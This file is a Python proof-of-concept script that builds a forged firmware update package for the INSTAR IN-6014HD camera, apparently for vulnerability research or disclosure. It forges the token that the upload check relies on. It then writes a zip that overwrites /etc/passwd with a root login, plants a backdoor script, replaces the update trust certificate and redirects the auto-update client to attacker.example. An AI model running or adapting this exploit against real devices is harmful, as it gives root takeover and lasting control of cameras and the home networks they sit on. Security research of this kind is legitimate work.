#!/usr/bin/env python3
"""Build an attacker-crafted INSTAR IN-6014HD update package (B05-19).

The Web upload path (upgrade.cgi in /mnt/mtd/ipc/ipc_server) accepts a *.pkg whose LAST 128 bytes are
    [u32 base64_len=64][64 base64 chars][60 bytes: not read by the check]
and whose 48 decoded bytes must be  [u32 type=0x1002][u32 flag=0x46567868][40-byte vendor string].
The vendor string is only printed.  Nothing in the token covers the zip payload, so the zip can hold
anything an attacker wants; the vendor installer (/mnt/mtd/ipc/upgrade) extracts it with `unzip -o -d /`.

usage: make_poc_pkg.py <out.pkg> <out.token> [--flag 0x46567869]
"""
import base64
import struct
import sys
import zipfile

TYPE_UPGRADE = 0x1002
FLAG = 0x46567868


def make_token(flag=FLAG, type_=TYPE_UPGRADE, vendor=b"PWN"):
    payload = struct.pack("<II", type_, flag) + vendor.ljust(40, b"\0")
    assert len(payload) == 48
    return struct.pack("<I", 64) + base64.b64encode(payload) + b"A" * 60


def make_pkg(out, token):
    if len(token) != 128:
        raise SystemExit("token must be 128 bytes")
    with zipfile.ZipFile(out, "w", zipfile.ZIP_STORED) as z:
        # 1) root file outside the application partition -> account takeover
        z.writestr("etc/passwd", "root:labpwn:0:0:root:/root:/bin/sh\n")
        # 2) WebUI version file read by the allexit.sh downgrade guard (build >= 745 -> guard silent)
        z.writestr("mnt/mtd/ipc/web/web.ini", '[vercfg]\nwebver\t\t\t= "1.22(758)      "\n')
        # 3) attacker code inside /mnt/mtd/ipc (made executable by `chmod -R a+x /mnt/mtd/ipc/*`)
        z.writestr("mnt/mtd/ipc/lab-backdoor",
                   '#!/bin/sh\necho "lab-backdoor: running with uid $(id -u) on $(hostname)"\n')
        # 4) the trust anchor and the configuration of the auto-update client live on the same partition
        z.writestr("mnt/mtd/ipc/cert/autoupdate.crt",
                   "-----BEGIN CERTIFICATE-----\nLAB-ATTACKER-CA (placeholder text, not a certificate)\n-----END CERTIFICATE-----\n")
        z.writestr("mnt/mtd/ipc/update/config",
                   "host_address = attacker.example\nuser = lab\npass = replaced-by-forged-package\n")
    with open(out, "ab") as f:          # the token the upload handler copies from the last 128 bytes
        f.write(token)


if __name__ == "__main__":
    if len(sys.argv) < 3:
        raise SystemExit(__doc__)
    flag = FLAG
    if "--flag" in sys.argv:
        flag = int(sys.argv[sys.argv.index("--flag") + 1], 0)
    tok = make_token(flag)
    make_pkg(sys.argv[1], tok)
    with open(sys.argv[2], "wb") as f:
        f.write(tok)
    print("token flag=%#x: %s" % (flag, tok[:72]))
    print("decoded:", base64.b64decode(tok[4:68]).hex())
    print("wrote", sys.argv[1], sys.argv[2])
